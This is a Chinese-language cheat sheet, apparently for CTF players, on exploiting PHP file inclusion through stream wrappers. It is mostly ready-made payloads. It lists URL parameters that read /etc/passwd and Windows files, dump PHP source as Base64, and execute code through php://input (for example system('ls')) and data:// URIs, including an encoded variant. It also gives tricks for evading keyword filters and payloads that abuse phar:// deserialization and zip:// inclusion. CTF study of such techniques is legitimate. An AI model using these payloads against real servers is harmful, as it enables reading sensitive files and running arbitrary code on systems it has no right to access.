
### 1. file:// 协议（读取本地文件）

<details>
<summary>点击查看用法与示例</summary>

作用：用于访问本地文件系统。在文件包含漏洞中，常用于读取服务器上的敏感文件（如 /etc/passwd）。
前提条件：无特殊限制，通常默认开启。

Payload 示例：
?file=file:///etc/passwd
?file=file:///C:/Windows/win.ini  (Windows 系统)

注意事项：必须是绝对路径。在 Linux 下，如果是相对路径，直接写 file=../../etc/passwd 即可，不需要加 file://。

</details>


### 2. php://filter 协议（读取源码）

<details>
<summary>点击查看用法与示例</summary>

作用：常用于读取 PHP 源码。因为直接包含 .php 文件，PHP 解释器会执行它，不会显示源码。使用 filter 可以进行 Base64 编码输出，从而绕过执行直接看到源码。
前提条件：无特殊限制，通常默认开启。

Payload 示例：

?file=php://filter/read=convert.base64-encode/resource=flag.php

?file=php://filter/convert.base64-encode/resource=index.php

输出处理：页面会输出一串 Base64 字符串，你需要复制下来进行在线 Base64 解码，即可看到文件源码。
常见绕过姿势：如果过滤了 php://，可以尝试大小写：pHp://FiLtEr/...；如果过滤了 base64，可以尝试其他编码或过滤链。

</details>


### 3. php://input 协议（执行代码）

<details>
<summary>点击查看用法与示例</summary>

作用：允许读取 HTTP 请求体（Request Body）中的原始数据，并将其作为 PHP 代码执行。
前提条件：
1. php.ini 中 allow_url_include 必须设置为 On（默认是 Off）。
2. 必须使用 POST 请求方法。

Payload 示例：
URL：?file=php://input
请求方法：POST
请求体 (Body)：
<?php system('ls'); ?>
或者
<?php phpinfo(); ?>

注意事项：如果题目过滤了 input 关键字，此方法失效。此外，它只读取原始数据，不解析 Content-Type。

</details>



### 4. data:// 协议（执行代码）
<details>
<summary>点击查看用法与示例</summary>

作用：允许将数据直接嵌入到 URL 中，并将其作为文件包含。常用于直接执行 PHP 代码。
前提条件：
1. php.ini 中 allow_url_include 必须设置为 On（默认是 Off）。
2. allow_url_fopen 必须开启。

Payload 示例：
?file=data://text/plain,<?php phpinfo();?>
?file=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+
(注：PD9waHAgcGhwaW5mbygpOz8+ 是 <?php phpinfo();?> 的 Base64 编码)

注意事项：如果题目过滤了 data 关键字，此方法失效。可以使用 data://text/plain;base64,... 绕过部分明文过滤。

</details>


#### phar:// 协议（反序列化）
<details>
<summary>点击查看用法与示例</summary>

作用：常配合文件上传使用，触发 Phar 反序列化漏洞。
Payload 示例：?file=phar://upload/test.jpg （假设 test.jpg 是一个伪造的 Phar 压缩包）

</details>


#### zip:// 协议（解压包含）
<details>
<summary>点击查看用法与示例</summary>

作用：包含压缩包内的文件。
Payload 示例：?file=zip://upload/test.zip%23shell.php （%23 是 # 的 URL 编码，用于分隔压缩包路径和内部文件名）

</details>